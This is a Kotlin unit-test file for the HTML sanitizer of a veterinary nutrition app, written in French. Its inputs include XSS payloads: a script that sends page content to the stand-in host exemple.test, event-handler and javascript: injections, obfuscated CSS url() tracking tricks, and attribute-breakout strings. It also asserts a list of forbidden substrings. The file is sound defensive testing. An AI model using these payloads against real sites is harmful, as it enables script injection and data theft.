package fr.vetbrain.vetnutri_mp.Export

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue

class AssainisseurHtmlTest {

    private fun assainir(html: String) = AssainisseurHtml.assainir(html)

    @Test
    fun miseEnFormeOrdinaireConservee() {
        assertEquals("<p>Donner <b>50 g</b> matin et soir.</p>", assainir("<p>Donner <b>50 g</b> matin et soir.</p>"))
        assertEquals("<ul><li>eau</li><li>croquettes</li></ul>", assainir("<ul><li>eau</li><li>croquettes</li></ul>"))
        assertEquals(
                "<table class=\"t\"><tr><td colspan=\"2\">a &amp; b</td></tr></table>",
                assainir("<table class='t'><tr><td colspan=2>a &amp; b</td></tr></table>")
        )
        assertEquals("ligne<br />suite", assainir("ligne<br/>suite"))
        assertEquals("1 &lt; 2 et 3 > 2", assainir("1 < 2 et 3 > 2"))
    }

    @Test
    fun graphiqueSvgDeLApplicationConserve() {
        val svg = "<div style=\"width: 100%; height: 17cm;\">" +
                "<svg width='100%' height='100%' viewBox='0 0 800 400' xmlns='http://www.w3.org/2000/svg' version='1.1'>" +
                "<rect width='800' height='400' fill='white' />" +
                "<line x1='40' y1='360' x2='760' y2='360' stroke='black' stroke-width='1' stroke-dasharray='5,5' />" +
                "<text x='10' y='200' font-family='Arial' font-size='12' text-anchor='middle' transform='rotate(-90 10 200)'>Poids (kg)</text>" +
                "<path d='M40,300 L80,280' fill='none' stroke='#4CAF50' stroke-width='2' />" +
                "<circle cx='40' cy='300' r='4' fill='blue' /></svg></div>"
        val propre = assainir(svg)
        for (morceau in listOf("<svg ", "viewBox=\"0 0 800 400\"", "xmlns=\"http://www.w3.org/2000/svg\"", "<rect ", "<line ",
                "stroke-dasharray=\"5,5\"", "transform=\"rotate(-90 10 200)\"", "Poids (kg)", "<path d=\"M40,300 L80,280\"",
                "<circle cx=\"40\"", "</svg></div>", "style=\"width: 100%; height: 17cm;\"")) {
            assertTrue(morceau in propre, "$morceau absent de $propre")
        }
    }

    @Test
    fun scriptsEtContenusActifsRetires() {
        assertEquals("<p>avant</p><p>après</p>", assainir("<p>avant</p><script>fetch('https://exemple.test/?'+document.body.innerHTML)</script><p>après</p>"))
        assertEquals("ab", assainir("a<SCRIPT src=//exemple.test/x.js></SCRIPT>b"))
        assertEquals("texte", assainir("<style>table{display:none}</style>texte"))
        assertEquals("", assainir("<iframe src='https://exemple.test'></iframe>"))
        assertEquals("", assainir("<script>jamais fermé"))
        assertEquals("fin", assainir("<!-- <script>x</script> -->fin"))
        assertEquals("ici", assainir("<a href=\"javascript:alert(1)\">ici</a>"))
        assertEquals("<svg>", assainir("<svg><foreignObject><body onload='x()'></body></foreignObject>"))
        assertEquals("", assainir("<link rel=stylesheet href=//exemple.test/x.css><meta http-equiv=refresh content='0;url=//exemple.test'><base href=//exemple.test>"))
        assertEquals("ok", assainir("<form action=//exemple.test><input name=a><button>ok</button></form>"))
    }

    @Test
    fun attributsDangereuxRetires() {
        assertEquals("<p>clic</p>", assainir("<p onclick=\"vol()\" ONMOUSEOVER=vol()>clic</p>"))
        assertEquals("<img alt=\"x\" />", assainir("<img src=\"https://exemple.test/pixel.gif\" alt=\"x\" onerror=\"vol()\"/>"))
        assertEquals("<img>", assainir("<img src=x onerror=vol()/>"))
        assertEquals("<img src=\"data:image/png;base64,iVBORw0KGgo=\">", assainir("<img src='data:image/png;base64,iVBORw0KGgo='>"))
        assertEquals("<img>", assainir("<img src='data:text/html;base64,PHNjcmlwdD4='>"))
        assertEquals("<img>", assainir("<img src='data:image/svg+xml;base64,PHN2Zz4='>"))
        // Une image distante se charge aussi sans url( : image-set("…").
        assertEquals("<div>x</div>", assainir("<div style='background-image:image-set(\"https://exemple.test/p.png\" 1x)'>x</div>"))
        assertEquals("<div>x</div>", assainir("<div style='background:IMAGE-SET( \"//exemple.test/p.png\" 1x)'>x</div>"))
        assertEquals("<div>x</div>", assainir("<div style=\"background:url(https://exemple.test/p.gif)\">x</div>"))
        assertEquals("<div>x</div>", assainir("<div style=\"background:u\\rl(//exemple.test)\">x</div>"))
        assertEquals("<div>x</div>", assainir("<div style=\"width: expression(alert(1))\">x</div>"))
        assertEquals("<div>x</div>", assainir("<div style=\"background:&#117;rl(//exemple.test)\">x</div>"))
        assertEquals("<rect />", assainir("<rect fill=\"url(https://exemple.test/#a)\" />"))
        assertEquals("<svg>", assainir("<svg xmlns=\"http://exemple.test/autre\">"))
    }

    @Test
    fun aucuneBaliseNiAttributHorsListeNeSort() {
        val entrees = listOf(
                "<p title=\"x\" id=a data-x=1 style='color:red'>t</p>",
                "<div><object data=x></object><embed src=x><video src=x></video></div>",
                "<p \"><script>alert(1)</script>",
                "<p a='>'><img src=x onerror=alert(1)>",
                "<<script>alert(1)</script>",
                "<p style='color:red' onclick=alert(1) style='x:url(//e)'>t</p>"
        )
        for (entree in entrees) {
            val propre = assainir(entree).lowercase()
            for (interdit in listOf("<script", "onerror", "onclick", "onload", "javascript:", "<object", "<embed", "<video", "url(", "http")) {
                assertFalse(interdit in propre, "« $interdit » dans « $propre » (entrée : $entree)")
            }
        }
    }

    @Test
    fun baliseJamaisFermeeDevientDuTexte() {
        val propre = assainir("avant <img src='x' onerror='alert(1)'")
        assertTrue(propre.startsWith("avant &lt;img"), propre)
        assertFalse('<' in propre, propre)
    }

    @Test
    fun couleurDUnTexteControlee() {
        assertEquals("#ff0000", AssainisseurHtml.couleurSure("#ff0000"))
        assertEquals("red", AssainisseurHtml.couleurSure(" red "))
        assertEquals("rgb(10, 20, 30)", AssainisseurHtml.couleurSure("rgb(10, 20, 30)"))
        assertNull(AssainisseurHtml.couleurSure(null))
        assertNull(AssainisseurHtml.couleurSure("red'><img src=x onerror=alert(1)>"))
        assertNull(AssainisseurHtml.couleurSure("red; background:url(//exemple.test)"))
    }

    @Test
    fun blocHtmlBrutEtCouleurAssainisDansUneSection() {
        val contenu = RichTextContent(blocks = listOf(
                TextBlock.RawHtml(id = "1", html = "<p>ok</p><script>vol()</script>"),
                TextBlock.Paragraph(id = "2", text = "rouge", formatting = TextFormatting(color = "red'><img src=x onerror=vol()>"))
        ))
        val html = HtmlSectionParser.parseContentToHtml(contenu)
        assertTrue("<p>ok</p>" in html)
        assertFalse("script" in html)
        assertFalse("onerror" in html)
        assertTrue("<p>rouge</p>" in html, html)
    }
}
